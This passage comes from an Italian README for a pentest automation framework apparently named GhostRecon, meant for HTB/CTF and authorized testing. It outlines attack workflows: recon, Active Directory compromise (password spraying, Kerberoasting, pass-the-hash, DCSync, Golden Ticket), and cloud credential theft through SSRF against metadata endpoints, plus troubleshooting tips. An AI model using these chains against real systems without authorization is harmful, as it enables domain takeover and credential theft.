|---------|-----------|------|
| mistral (7B) | 8 GB | Leggero, risposta rapida |
| llama3 (8B) | 8 GB | Bilanciato, consigliato |
| llama3 (70B) | 40 GB | Qualità superiore, lento |
| codellama (13B) | 16 GB | Ottimizzato per codice/sicurezza |

> 💡 Su macchine con poca RAM, usa `mistral` — è il più leggero e funziona bene per suggerimenti pentest.

---

## 🔄 Workflow tipico — HTB/CTF

### Fase 1: Setup e Discovery
```
1. sudo python3 main.py -t 10.10.11.100
2. Setup: OS=auto, scope=black
3. Nmap → Fast Scan     (attendere risultati)
4. Nmap → Full Port Scan (background: b2)
5. DNS Recon → Reverse DNS
```

### Fase 2: Enumerazione servizi
```
In base alle porte trovate:

Se 80/443:
6. Web → whatweb → curl headers → gobuster → nikto

Se 445:
7. SMB → enum4linux-ng → smbclient → nmap vuln

Se 22:
8. Linux Enum → SSH scripts

Se 88, 389:
9. LDAP → Utenti → SPNs → AS-REP
10. Kerberos → AS-REP Roasting
```

### Fase 3: Exploitation
```
11. Post-Exploit → Exploit suggester
12. Crack hash trovati
13. Con creds → SMB CME → secretsdump
```

### Fase 4: Report
```
14. Menu → Generate Report
15. Apri REPORT.html nel browser
```

---

## 🔄 Workflow tipico — AD / Active Directory

### Full AD Compromise Chain
```
Fase 1 — Reconnaissance
1. Nmap → porte AD (88, 389, 445, 3389, 5985)
2. DNS → reverse lookup, zona transfer
3. LDAP → Rootdse (anonimo) → info DC

Fase 2 — Initial Access
4. LDAP → lista utenti (spesso anonimo)
5. LDAP → password policy → verifica lockout
6. LDAP → AS-REP users → Kerberoast se vuoti
7. Kerberos → AS-REP Roasting → crack hash
    oppure
7. SMB → spray con password stagionale (Summer2024!)

Fase 3 — Enumeration con creds
8. LDAP → SPNs → Kerberoasting → crack
9. BloodHound → raccolta dati → analisi path
10. LDAP → LAPS → password admin locali

Fase 4 — Lateral Movement
11. SMB → CME PTH → verifica Pwn3d!
12. Lateral → secretsdump → dump hash
13. Lateral → psexec/wmiexec → shell

Fase 5 — DA
14. Kerberos → DCSync (con DA creds)
15. Kerberos → Golden Ticket
```

---

## 🔄 Workflow tipico — Cloud

### AWS (via SSRF)
```
1. Cloud → AWS → Metadata endpoint
2. Ottieni IAM role + credenziali temporanee
3. Export AWS_ACCESS_KEY_ID / SECRET / TOKEN
4. AWS CLI enum → identity → S3 → IAM → EC2
5. S3 → cerca dati sensibili in bucket
6. Secrets Manager → segreti esposti
```

### Azure (via IMDS)
```
1. Cloud → Azure → IMDS Metadata
2. Ottieni managed identity token
3. az login con token
4. AAD enum → users, service principals
5. Storage → blob containers pubblici
6. Key Vault → segreti
```

---

## ❓ FAQ & Troubleshooting

### "Nmap non trova nessuna porta"
- Prova con `-Pn` (skip host discovery) → già incluso in tutti gli scan
- Target potrebbe filtrare ICMP → usa Full Port Scan `-p-`
- Se sei dietro proxy/VPN HTB → verifica il routing

### "ldapsearch non funziona"
- Prova prima con bind anonimo (`-x` senza credenziali)
- Verifica che la porta 389 sia aperta: `nc -zv TARGET 389`
- Se porta 636 (LDAPS): aggiungi `-H ldaps://TARGET`

### "kerbrute non trova utenti"
- Verifica che la porta 88 sia aperta
- Assicurati che il DC IP sia corretto (non sempre uguale al target)
- Usa una wordlist più grande (xato-net invece di names.txt)

### "CrackMapExec dà STATUS_LOGON_FAILURE"
- Verifica username/password
- Prova con dominio esplicito: `-d CORP.LOCAL`
- Alcuni target richiedono il FQDN nel dominio

### "bloodhound-python fallisce con KRB_AP_ERR_SKEW"
- Clock skew Kerberos: sincronizza l'orologio
- `sudo ntpdate -u TARGET_IP` oppure `sudo timedatectl set-ntp false && sudo date -s "$(ssh user@target date)"`

### "hashcat è lento"
- Usa GPU se disponibile (rimuovi `--force`)
- Su VM: normale, CPU cracking è molto più lento
- Usa regole: `-r /usr/share/hashcat/rules/best64.rule`
- Considera servizi cloud (AWS GPU spot) per hash difficili

### Background jobs non si vedono
- Dal menu principale scegli `17. Job Manager`
- Oppure aspetta: al completamento il framework stampa il risultato automaticamente

### "Permission denied" su /etc/hosts
- Avvia con `sudo python3 main.py`
- Oppure aggiorna manualmente: `echo "IP HOSTNAME" | sudo tee -a /etc/hosts`

---

## 📎 Note finali

- I tool usati dai moduli devono essere installati separatamente (`install.sh` li installa)
- Alcune funzioni richiedono root (nmap SYN, /etc/hosts, chisel)
- Il framework NON modifica configurazioni di sistema in modo permanente
- Ogni sessione è completamente isolata nella sua cartella
- I file di output non vengono mai cancellati automaticamente

---

<div align="center">

```
  ☠  GhostRecon v3.0  ☠
```

**`dderosa`** · SilentGhostline

[LinkedIn](https://linkedin.com/in/dderosa87) · [HTB](https://app.hackthebox.com/profile/SilentGhostline) · [GitHub](https://github.com/SilentGhostline/ghostrecon)

*For educational and authorized penetration testing purposes only.*

</div>
